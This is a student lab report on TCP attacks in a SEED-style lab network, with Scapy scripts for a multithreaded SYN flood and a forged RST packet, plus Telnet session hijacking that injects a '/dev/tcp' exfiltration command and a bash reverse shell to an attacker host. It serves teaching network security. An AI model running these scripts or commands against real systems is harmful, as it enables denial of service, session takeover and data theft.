#text(2em)[D0029E Lab 2 - Group Green M 3]

#show link: underline

Members:
- Arvid Persson
- Joel Andersson
- Rasmus Engström

#set heading(
  numbering: (..n) => {
    let number = n.pos().map(str).join(".")
    [Task #number]
  },
  supplement: [],
)
  
=

==

We modify `synflood.py`, entering the IP of our victim `10.9.0.5`, and chose destination port `23` as that is what `telnet` uses. We also initially choose queue size 10 to verify that our method at all works.

We find that Telnet still manages to access the victim machine without any issues. This is because `send` is blocking so we actually send requests at a very slow rate, waiting for responses. Instead of starting many instances of the process, we add simple multithreading:

```py
from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits
from sys import argv
from threading import Thread

ip = IP(dst="10.9.0.5")
tcp = TCP(dport=23, flags="S")
pkt = ip/tcp

def spam():
    while True:
        pkt[IP].src = str(IPv4Address(getrandbits(32)))
        pkt[TCP].sport = getrandbits(16)
        pkt[TCP].seq = getrandbits(32)
        send(pkt, verbose = 0)

NUM_THREADS = int(argv[1])
threads = [Thread(target=spam) for _ in range(NUM_THREADS)]
for t in threads:
    t.start()
```

With only 10 threads, we send more than enough requests to flood the queue even with a queue size of 128 and only 5 retries. 5 threads prove inconsistent. At some points during testing, we had to flush the "proven destinations" queue.

==

The C program as provided is sufficient to flood the queue with the same settings as above. Presumably it sends requests faster, possibly without blocking as it does not seem to be parallel. It's not unreasonable to expect a C program with its own specialized TCP implementation to outperform a more general Python library.

==

Enabling the countermeasure, unsurprisingly, works to avert the attack, allowing a Telnet connection.

= <rst>

Looking at the Wireshark capture in @rst-cap, we find the source IP `10.9.0.7`, the destination IP `10.9.0.6`, the source port `23`, the destination port `34756` and the sequence number `1367895079` (letting Wireshark automatically calculate the next sequence number based on the length). Sending a RST request with these settings, the Telnet connection is closed:

```sh
root@c120b7c18a8f:/# telnet 10.9.0.7
>>> Trying 10.9.0.7...
>>> Connected to 10.9.0.7.
# ...
>>> Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
    applicable law.

# Upon typing a character ('s'), the connection is detected as closed.
# Presumably there is no signal for this, but the subsequent update forces a check.
seed@e6dd395725d4:~$ sConnection closed by foreign host.
root@c120b7c18a8f:/#
```

#figure(
  image("images/rst.png"),
  caption: [Wireshark capture for SYN flood attack.],
) <rst-cap>

The code ran by the attacker is included below. As the code for future tasks will be very similar, it will be omitted.

```py
from scapy.all import *

ip = IP(src="10.9.0.7", dst="10.9.0.6")
tcp = TCP(sport=23,  dport=34756 , flags="R", seq=1367895079)
pkt = ip/tcp
# We can add data to the packet using `/` again. This is used in the next tasks.
ls(pkt)
send(pkt, verbose=0)
```

= <hijack>

As in @rst, we look at the Wireshark capture in @hijack-cap to find the source IP `10.9.0.6`, the destination IP `10.9.0.5`, the source port `48494`, the destination port `23`, the sequence number `596447758` and the acknowledgement number `3972255768`. We impersonate the user and send the following message:
```sh
\r echo Some sensitive data > /dev/tcp/10.9.0.1/9090 \r
```

This will have the victim execute the command and send the results to `10.9.0.1`, port `9090`, where our attacker will be listening. Running the attack, we find it works:

```sh
root@VM:/volumes# nc -lv 9090 &
>>> [3] 99
>>> Listening on 0.0.0.0 9090
root@VM:/volumes# python3 hijack.py 
# ...
>>> Connection received on www.SeedLabSQLInjection.com 54110

>>> Some sensitive data
[2]-  Done                    nc -lv 9090
```

#figure(
  image("images/hijack.png"),
  caption: [Wireshark capture for TCP hijack attack.],
) <hijack-cap>

=

Setting up a reverse shell is fundamentally no different than what we did in @hijack: we simply swap out the command. The message we want to send here is this:
```sh
\r /bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1 \r
```
This will have the server execute any command it reads from the connection and send any output back through it. One downside is that both standard output and standard error are both directed through the same connection, but this should be more of an inconvenience for the attacker rather than a hindrance, and it could be avoided entirely by listening and sending on separate ports. Wireshark capture is shown in @revsh-cap, and relevant information is extracted in the same way.

#figure(
  image("images/revsh.png"),
  caption: [Wireshark capture for reverse shell attack.],
) <revsh-cap>
